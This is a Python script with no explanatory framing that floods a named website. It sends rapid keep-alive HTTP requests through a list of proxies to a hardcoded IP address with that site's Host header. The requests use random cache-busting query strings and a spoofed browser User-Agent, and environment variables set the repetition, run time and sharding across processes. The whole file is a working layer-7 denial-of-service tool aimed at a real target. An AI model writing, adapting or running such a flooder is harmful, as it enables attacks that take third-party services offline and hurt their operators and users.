import socket,threading,time,random,os
import sys
pf=os.path.join(os.path.dirname(os.path.abspath(__file__)),'proxies.txt')
proxies=[l.strip() for l in open(pf) if ':' in l]
rep=int(os.environ.get('REPEAT','1'))
if rep>1: proxies=proxies*rep
DUR=float(os.environ.get('DUR','10')); NPROC=int(os.environ.get('NPROC','1')); SHARD=int(os.environ.get('SHARD','0'))
if NPROC>1: proxies=[p for i,p in enumerate(proxies) if i%NPROC==SHARD]
paths=['/robots.txt','/sitemap.xml','/faq/','/terms-of-use/','/contact/','/privacy-policy/']
end=time.time()+DUR; total=[0]; errs=[0]
def read_resp(s):
    buf=b''
    while b'\r\n\r\n' not in buf:
        d=s.recv(4096)
        if not d: return False
        buf+=d
    head,body=buf.split(b'\r\n\r\n',1)
    cl=0; chunked=False
    for line in head.split(b'\r\n')[1:]:
        if line.lower().startswith(b'content-length:'):
            try: cl=int(line.split(b':')[1].strip())
            except: cl=0
        if b'chunked' in line.lower(): chunked=True
    if chunked:
        while b'0\r\n\r\n' not in body:
            d=s.recv(4096)
            if not d: break
            body+=d
    else:
        while len(body)<cl:
            d=s.recv(4096)
            if not d: break
            body+=d
    return b'connection: close' not in head.lower()
def worker(pp,k):
    h,p=pp.split(':')[:2]; p=int(p)
    while time.time()<end:
        s=None
        try:
            s=socket.create_connection((h,p),timeout=3); s.settimeout(4)
            while time.time()<end:
                path=random.choice(paths)+'?px='+str(random.getrandbits(48))+str(k)
                req=f'GET http://51.222.249.133{path} HTTP/1.1\r\nHost: tubidy.cc\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n'.encode()
                s.sendall(req); alive=read_resp(s); total[0]+=1; k+=1
                if not alive: break
        except Exception:
            errs[0]+=1
        finally:
            try: s.close()
            except: pass
threads=[threading.Thread(target=worker,args=(pp,k),daemon=True) for k,pp in enumerate(proxies)]
t0=time.time()
for t in threads: t.start()
for t in threads: t.join()
dt=time.time()-t0
print(f'proxies={len(proxies)} reqs={total[0]} errs={errs[0]} dt={dt:.1f} rps={total[0]/dt:.1f}')
